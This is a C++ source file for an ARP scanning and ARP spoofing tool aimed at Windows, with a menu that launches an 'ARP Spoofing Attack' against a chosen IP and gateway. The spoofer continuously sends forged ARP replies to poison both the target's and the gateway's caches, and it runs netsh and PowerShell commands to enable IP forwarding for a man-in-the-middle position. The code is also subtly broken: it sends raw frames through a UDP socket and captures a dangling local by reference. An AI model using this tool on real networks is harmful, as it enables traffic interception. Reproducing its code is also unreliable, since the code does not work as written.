#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <chrono>
#include <thread>
#include <vector>
#include <map>
#include <functional>
#include <mutex>
#include <atomic>

#ifdef _WIN32
    #define WIN32_LEAN_AND_MEAN
    #include <windows.h>
    #include <winsock2.h>
    #include <iphlpapi.h>
    #include <ws2tcpip.h>
    #pragma comment(lib, "iphlpapi.lib")
    #define CLEAR_SCREEN system("cls")
#else
    #include <unistd.h>
    #include <sys/socket.h>
    #include <netinet/in.h>
    #include <arpa/inet.h>
    #define CLEAR_SCREEN system("clear")
#endif

bool enableIpForwarding() {
    #ifdef _WIN32
    HKEY hKey;
    if (RegOpenKeyEx(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Services\\Tcpip\\Parameters",
        0, KEY_WRITE, &hKey) == ERROR_SUCCESS) {
        DWORD val = 1;
        RegSetValueEx(hKey, "IPEnableRouter", 0, REG_DWORD, (LPBYTE)&val, sizeof(val));
        RegCloseKey(hKey);
        printf("[+] IP forwarding enabled via registry\n");
        return true;
    }
    RegCloseKey(hKey);
    #endif
    return false;
}

void runNetshForward() {
    #ifdef _WIN32
    system("netsh interface ipv4 set ipforwarding enabled 2>nul");
    #endif
}

#define ETH_P_ARP 0x0806
#define BROADCAST_MAC "\xFF\xFF\xFF\xFF\xFF\xFF"

#pragma pack(push, 1)
struct EthArpHdr {
    unsigned char eth_dst[6];
    unsigned char eth_src[6];
    unsigned short eth_type;
    unsigned short arp_hw;
    unsigned short arp_proto;
    unsigned char arp_hw_len;
    unsigned char arp_proto_len;
    unsigned short arp_op;
    unsigned char arp_sha[6];
    unsigned char arp_spa[4];
    unsigned char arp_tha[6];
    unsigned char arp_tpa[4];
};
#pragma pack(pop)

void macToStr(const unsigned char* mac, char* str) {
    sprintf(str, "%02X:%02X:%02X:%02X:%02X:%02X", mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
}

void ipToStr(const unsigned char* ip, char* str) {
    sprintf(str, "%d.%d.%d.%d", ip[0], ip[1], ip[2], ip[3]);
}

bool parseIp(const char* s, unsigned char* ip) {
    int a, b, c, d;
    if (sscanf(s, "%d.%d.%d.%d", &a, &b, &c, &d) == 4) {
        ip[0] = (unsigned char)a; ip[1] = (unsigned char)b;
        ip[2] = (unsigned char)c; ip[3] = (unsigned char)d;
        return true;
    }
    return false;
}

struct Device {
    unsigned char ip[4];
    unsigned char mac[6];
    bool alive;
    time_t seen;
};

class ArpTable {
    std::map<std::string, Device> entries;
    std::mutex mtx;
public:
    void add(const unsigned char* ip, const unsigned char* mac) {
        std::lock_guard<std::mutex> lock(mtx);
        char ipstr[16]; ipToStr(ip, ipstr);
        Device d; memcpy(d.ip, ip, 4); memcpy(d.mac, mac, 6);
        d.alive = true; d.seen = time(NULL);
        entries[ipstr] = d;
    }
    bool find(const unsigned char* ip, unsigned char* mac) {
        std::lock_guard<std::mutex> lock(mtx);
        char ipstr[16]; ipToStr(ip, ipstr);
        auto it = entries.find(ipstr);
        if (it != entries.end()) { memcpy(mac, it->second.mac, 6); return true; }
        return false;
    }
    void print() {
        std::lock_guard<std::mutex> lock(mtx);
        for (auto& kv : entries) {
            char m[18]; macToStr(kv.second.mac, m);
            char ipstr[16]; ipToStr(kv.second.ip, ipstr);
            printf("%-16s | %-18s\n", ipstr, m);
        }
    }
    size_t count() { std::lock_guard<std::mutex> lock(mtx); return entries.size(); }
};

#ifdef _WIN32
bool getAdapterInfo(unsigned char* mac, unsigned char* ip, unsigned char* gw) {
    PIP_ADAPTER_INFO ai = NULL;
    ULONG sz = 15000;
    DWORD r;
    do { ai = (PIP_ADAPTER_INFO)malloc(sz); r = GetAdaptersInfo(ai, &sz); }
    while (r == ERROR_BUFFER_OVERFLOW && (free(ai), ai = NULL, true));
    if (r != NO_ERROR) return false;

    for (PIP_ADAPTER_INFO p = ai; p; p = p->Next) {
        char* ipStr = p->IpAddressList.IpAddress.String;
        char* gwStr = p->GatewayList.IpAddress.String;

        if (ipStr && gwStr && strcmp(ipStr, "0.0.0.0") && strcmp(gwStr, "0.0.0.0")) {
            memcpy(mac, p->Address, 6);
            parseIp(ipStr, ip);
            parseIp(gwStr, gw);
            free(ai); return true;
        }
    }
    free(ai); return false;
}
#else
bool getAdapterInfo(unsigned char* mac, unsigned char* ip, unsigned char* gw) { return false; }
#endif

class ArpScanner {
    SOCKET sock, rawSock;
    ArpTable& table;
    unsigned char loc_mac[6], loc_ip[4];
public:
    ArpScanner(ArpTable& t) : sock(INVALID_SOCKET), rawSock(INVALID_SOCKET), table(t) {
        memset(loc_mac, 0, 6); memset(loc_ip, 0, 4);
    }
    bool init() {
        #ifdef _WIN32
        WSADATA ws; if (WSAStartup(MAKEWORD(2,2), &ws)) return false;
        #endif

        sock = socket(AF_INET, SOCK_DGRAM, 0);
        if (sock == INVALID_SOCKET) return false;

        rawSock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
        if (rawSock == INVALID_SOCKET) {
            rawSock = socket(AF_INET, SOCK_RAW, IPPROTO_IP);
        }

        return sock != INVALID_SOCKET;
    }
    void setLocalInfo(const unsigned char* mac, const unsigned char* ip) {
        memcpy(loc_mac, mac, 6); memcpy(loc_ip, ip, 4);
    }
    void close() {
        if (sock != INVALID_SOCKET) { closesocket(sock); sock = INVALID_SOCKET; }
        if (rawSock != INVALID_SOCKET) { closesocket(rawSock); rawSock = INVALID_SOCKET; }
    }

    bool sendArp(const unsigned char* tgt_ip) {
        unsigned char pkt[60];
        memset(pkt, 0, 60);
        memset(pkt, 0xFF, 6);
        memcpy(pkt + 6, loc_mac, 6);
        *(unsigned short*)(pkt + 12) = htons(0x0806);
        *(unsigned short*)(pkt + 14) = htons(1);
        *(unsigned short*)(pkt + 16) = htons(0x0800);
        pkt[18] = 6; pkt[19] = 4;
        *(unsigned short*)(pkt + 20) = htons(1);
        memcpy(pkt + 22, loc_mac, 6);
        memcpy(pkt + 28, loc_ip, 4);
        memset(pkt + 38, 0, 6);
        memcpy(pkt + 44, tgt_ip, 4);

        struct sockaddr_in dest;
        memset(&dest, 0, sizeof(dest));
        dest.sin_family = AF_INET;
        memcpy(&dest.sin_addr, tgt_ip, 4);

        return sendto(sock, (char*)pkt, 60, 0, (sockaddr*)&dest, sizeof(dest)) > 0;
    }

    bool receiveArpReply(unsigned char* resultIp, unsigned char* resultMac) {
        unsigned char buf[1024];
        struct sockaddr_in from;
        int fromlen = sizeof(from);

        if (rawSock != INVALID_SOCKET) {
            fd_set fds;
            FD_ZERO(&fds);
            FD_SET(rawSock, &fds);
            struct timeval tv;
            tv.tv_sec = 0;
            tv.tv_usec = 500000;

            int ret = select(rawSock + 1, &fds, NULL, NULL, &tv);
            if (ret > 0) {
                int len = recvfrom(rawSock, (char*)buf, sizeof(buf), 0, (sockaddr*)&from, &fromlen);
                if (len >= 60) {
                    unsigned short* ethType = (unsigned short*)(buf + 12);
                    if (*ethType == htons(0x0806)) {
                        unsigned short* arpOp = (unsigned short*)(buf + 20);
                        if (*arpOp == htons(2)) {
                            memcpy(resultMac, buf + 22, 6);
                            memcpy(resultIp, buf + 28, 4);
                            return true;
                        }
                    }
                }
            }
        }

        return false;
    }

    bool scanRange(const unsigned char* start, const unsigned char* end) {
        int s = (start[0]<<24)|(start[1]<<16)|(start[2]<<8)|start[3];
        int e = (end[0]<<24)|(end[1]<<16)|(end[2]<<8)|end[3];

        printf("[*] Scanning %d.%d.%d.%d - %d.%d.%d.%d\n", start[0],start[1],start[2],start[3], end[0],end[1],end[2],end[3]);
        printf("%-16s | %-18s\n", "IP Address", "MAC Address");
        printf("-----------------|-------------------\n");

        int sent = 0;
        for (int i = s; i <= e; i++) {
            unsigned char tip[4] = {(unsigned char)(i>>24),(unsigned char)(i>>16),
                                    (unsigned char)(i>>8),(unsigned char)i};
            sendArp(tip);
            sent++;
            if (sent % 50 == 0) printf("[*] Sent %d ARP requests...\n", sent);
            std::this_thread::sleep_for(std::chrono::milliseconds(10));
        }

        printf("\n[*] Waiting for ARP responses...\n");
        std::this_thread::sleep_for(std::chrono::milliseconds(3000));

        #ifdef _WIN32
        MIB_IPNETTABLE* ipnet = NULL;
        ULONG sz = 0;
        DWORD result = GetIpNetTable(ipnet, &sz, FALSE);
        if (result == ERROR_INSUFFICIENT_BUFFER) {
            ipnet = (MIB_IPNETTABLE*)malloc(sz);
            result = GetIpNetTable(ipnet, &sz, FALSE);
        }

        int found = 0;
        if (result == NO_ERROR && ipnet) {
            for (DWORD i = 0; i < ipnet->dwNumEntries; i++) {
                MIB_IPNETROW* row = &ipnet->table[i];
                if (row->dwPhysAddrLen == 6 && row->dwAddr != 0) {
                    unsigned char ip[4];
                    ip[0] = row->dwAddr & 0xFF;
                    ip[1] = (row->dwAddr >> 8) & 0xFF;
                    ip[2] = (row->dwAddr >> 16) & 0xFF;
                    ip[3] = (row->dwAddr >> 24) & 0xFF;

                    if (ip[0] == start[0] && ip[1] == start[1] && ip[2] == start[2]) {
                        bool allZero = true;
                        for (int j = 0; j < 6; j++) {
                            if (row->bPhysAddr[j] != 0) { allZero = false; break; }
                        }
                        if (!allZero) {
                            char ipstr[16], macstr[18];
                            ipToStr(ip, ipstr);
                            macToStr(row->bPhysAddr, macstr);
                            printf("%-16s | %-18s\n", ipstr, macstr);
                            table.add(ip, row->bPhysAddr);
                            found++;
                        }
                    }
                }
            }
            free(ipnet);
        }
        #else
        int found = 0;
        #endif

        printf("\n[*] Scan complete. Found %d online devices.\n", found);
        return true;
    }
};

class ArpSpoofer {
    SOCKET sock, rawSock;
    std::atomic<bool> running;
    std::thread thr, fwdThread;
    unsigned char loc_mac[6], loc_ip[4], gw_ip[4], tgt_mac[6], tgt_ip[4];
    bool forwardingEnabled;
public:
    ArpSpoofer() : sock(INVALID_SOCKET), rawSock(INVALID_SOCKET), running(false), forwardingEnabled(false) {}
    ~ArpSpoofer() { stop(); close(); }

    bool init() {
        #ifdef _WIN32
        WSADATA ws; if (WSAStartup(MAKEWORD(2,2), &ws)) return false;
        printf("[*] Initializing ARP spoofer...\n");
        #endif

        sock = socket(AF_INET, SOCK_DGRAM, 0);
        rawSock = socket(AF_INET, SOCK_RAW, IPPROTO_IP);
        if (rawSock == INVALID_SOCKET) {
            rawSock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
        }

        if (sock == INVALID_SOCKET) return false;

        int broadcast = 1;
        setsockopt(sock, SOL_SOCKET, SO_BROADCAST, (char*)&broadcast, sizeof(broadcast));

        if (rawSock != INVALID_SOCKET) {
            int one = 1;
            setsockopt(rawSock, IPPROTO_IP, IP_HDRINCL, (char*)&one, sizeof(one));
        }

        printf("[*] Note: Run as Administrator for full functionality\n");
        printf("[*] Windows: Run as Admin, Linux: Run as sudo\n");

        return true;
    }
    void close() {
        stop();
        if (sock != INVALID_SOCKET) { closesocket(sock); sock = INVALID_SOCKET; }
        if (rawSock != INVALID_SOCKET) { closesocket(rawSock); rawSock = INVALID_SOCKET; }
    }

    void spoof(const unsigned char* lip, const unsigned char* lmac,
               const unsigned char* gip, const unsigned char* tip, const void* tmac) {
        memcpy(loc_ip, lip, 4); memcpy(loc_mac, lmac, 6);
        memcpy(gw_ip, gip, 4); memcpy(tgt_ip, tip, 4); memset(tgt_mac, 0, 6);
        running = true;

        #ifdef _WIN32
        printf("\n[*] Enabling IP forwarding...\n");

        printf("[*] Running: netsh interface ip set forwarding enable\n");
        system("netsh interface ip set forwarding \"WLAN\" enable 2>nul");
        system("netsh interface ip set forwarding \"Wi-Fi\" enable 2>nul");
        system("netsh interface ip set forwarding \"以太网\" enable 2>nul");

        printf("\n[*] Trying PowerShell method...\n");
        system("powershell -Command \"Set-NetIPForwarding -Enabled True\" 2>nul");

        printf("\n[*] Trying network sharing method...\n");
        system("netsh wlan show hostednetwork 2>nul | findstr \"状态\" 2>nul");

        printf("\n[+] IP forwarding setup complete\n");
        printf("[*] If forwarding not working, try manually in Admin CMD:\n");
        printf("[*] Option 1: netsh interface ip set forwarding \"Wi-Fi\" enable\n");
        printf("[*] Option 2: Control Panel -> Network and Sharing -> Adapter Properties -> Sharing -> Enable\n");
        #endif

        int spoofCount = 0;
        thr = std::thread([this, &spoofCount]() {
            while (running) {
                unsigned char pkt1[60], pkt2[60];
                spoofCount++;

                memset(pkt1, 0, 60);
                memset(pkt1, 0xFF, 6);
                memcpy(pkt1 + 6, loc_mac, 6);
                *(unsigned short*)(pkt1 + 12) = htons(0x0806);
                *(unsigned short*)(pkt1 + 14) = htons(1);
                *(unsigned short*)(pkt1 + 16) = htons(0x0800);
                pkt1[18] = 6; pkt1[19] = 4;
                *(unsigned short*)(pkt1 + 20) = htons(2);
                memcpy(pkt1 + 22, loc_mac, 6);
                memcpy(pkt1 + 28, gw_ip, 4);
                memset(pkt1 + 38, 0xFF, 6);
                memcpy(pkt1 + 44, tgt_ip, 4);

                struct sockaddr_in dest1;
                memset(&dest1, 0, sizeof(dest1));
                dest1.sin_family = AF_INET;
                memcpy(&dest1.sin_addr, tgt_ip, 4);

                int sent1 = sendto(sock, (char*)pkt1, 60, 0, (sockaddr*)&dest1, sizeof(dest1));

                memset(pkt2, 0, 60);
                memset(pkt2, 0xFF, 6);
                memcpy(pkt2 + 6, loc_mac, 6);
                *(unsigned short*)(pkt2 + 12) = htons(0x0806);
                *(unsigned short*)(pkt2 + 14) = htons(1);
                *(unsigned short*)(pkt2 + 16) = htons(0x0800);
                pkt2[18] = 6; pkt2[19] = 4;
                *(unsigned short*)(pkt2 + 20) = htons(2);
                memcpy(pkt2 + 22, loc_mac, 6);
                memcpy(pkt2 + 28, tgt_ip, 4);
                memset(pkt2 + 38, 0xFF, 6);
                memcpy(pkt2 + 44, gw_ip, 4);

                struct sockaddr_in dest2;
                memset(&dest2, 0, sizeof(dest2));
                dest2.sin_family = AF_INET;
                memcpy(&dest2.sin_addr, gw_ip, 4);

                int sent2 = sendto(sock, (char*)pkt2, 60, 0, (sockaddr*)&dest2, sizeof(dest2));

                char tgtstr[16], gwstr[16];
                ipToStr(tgt_ip, tgtstr);
                ipToStr(gw_ip, gwstr);
                printf("[*] [%d] Spoof: T(%s)<-G(%s) sent:%d,%d\n", spoofCount, tgtstr, gwstr, sent1, sent2);

                std::this_thread::sleep_for(std::chrono::milliseconds(800));
            }
        });
    }

    void stop() { running = false; if (thr.joinable()) thr.join(); }
};

void printBanner() {
    printf("\n");
    printf("   ____  ____   ____   ____   ______\n");
    printf("  / __ \\/ __ \\ / __ \\ / __ \\ / ____/\n");
    printf(" / / / / /_/ // / / // / / / / __/\n");
    printf("/ /_/ / _, _// /_/ // /_/ / / /___\n");
    printf("/_____/_/ |_|/_____//_____/ /_____/\n");
    printf("\n  ARP Security Testing Tool v1.0\n");
    printf("  For Authorized Testing Only\n\n");
}

void printMenu() {
    printf("========================================\n");
    printf("           [ Main Menu ]\n");
    printf("========================================\n");
    printf("  1. ARP Scanner (Discover devices)\n");
    printf("  2. ARP Spoofing Attack\n");
    printf("  3. View ARP Cache\n");
    printf("  4. Exit\n");
    printf("========================================\n");
    printf("  Select: ");
}

int main() {
    printBanner();

    unsigned char loc_mac[6], loc_ip[4], gw_ip[4];
    if (!getAdapterInfo(loc_mac, loc_ip, gw_ip)) {
        printf("[ERROR] Failed to get network info\n");
        return 1;
    }

    char m[18], i[16];
    macToStr(loc_mac, m); ipToStr(loc_ip, i);
    printf("[INFO] MAC: %s\n", m);
    printf("[INFO] Local IP: %s\n", i);
    ipToStr(gw_ip, i);
    printf("[INFO] Gateway: %s\n\n", i);

    ArpTable table;
    ArpScanner scanner(table);
    ArpSpoofer spoofer;

    if (!scanner.init()) {
        printf("[ERROR] Failed to init scanner\n");
        return 1;
    }
    scanner.setLocalInfo(loc_mac, loc_ip);

    int opt;
    while (1) {
        printMenu();
        if (scanf("%d", &opt) != 1) opt = 0;
        while (getchar() != '\n');

        switch (opt) {
            case 1: {
                unsigned char start[4] = {loc_ip[0], loc_ip[1], loc_ip[2], 1};
                unsigned char end[4] = {loc_ip[0], loc_ip[1], loc_ip[2], 254};
                scanner.scanRange(start, end);
                break;
            }
            case 2: {
                if (!spoofer.init()) { printf("[ERROR] Init failed\n"); break; }
                printf("\n========================================");
                printf("\n[!] IMPORTANT: Run as Administrator!");
                printf("\n[!] Press Windows key, type 'cmd', right-click, Run as admin");
                printf("\n========================================\n\n");
                printf("Target IP: "); char ipstr[32]; scanf("%s", ipstr);
                while (getchar() != '\n');
                unsigned char tip[4]; parseIp(ipstr, tip);

                char tgts[16]; ipToStr(tip, tgts);
                printf("\n[*] Target: %s\n", tgts);
                printf("[*] Gateway: %d.%d.%d.%d\n", gw_ip[0], gw_ip[1], gw_ip[2], gw_ip[3]);

                printf("\n[*] Starting attack...\n");
                printf("[*] Enabling IP forwarding...\n");

                system("netsh interface ip set forwarding \"WLAN\" enable 2>nul");
                system("netsh interface ip set forwarding \"Wi-Fi\" enable 2>nul");
                system("powershell -Command \"Set-NetIPForwarding -Enabled True\" 2>nul");

                printf("\n[*] For WiFi to work properly, you may need to:\n");
                printf("[*] 1. Go to Control Panel -> Network and Internet -> Network Connections\n");
                printf("[*] 2. Right-click on your Wi-Fi adapter -> Properties\n");
                printf("[*] 3. Click 'Allow other network users to connect through this computer'\n");
                printf("[*] Or run as Admin and then manually enable sharing\n");

                spoofer.spoof(loc_ip, loc_mac, gw_ip, tip, NULL);
                printf("\n[*] Attack in progress...\n");
                printf("[*] Note: For full MITM on WiFi, use Cain/Ettercap or enable adapter sharing\n");
                printf("[*] Press Enter to stop attack\n\n");
                getchar();
                spoofer.stop();
                printf("\n[+] Attack stopped.\n");
                break;
            }
            case 3: {
                table.print();
                break;
            }
            case 4: {
                printf("\n[INFO] Exiting...\n");
                scanner.close();
                spoofer.close();
                return 0;
            }
            default: printf("[ERROR] Invalid option\n"); break;
        }
    }

    scanner.close();
    spoofer.close();
    return 0;
}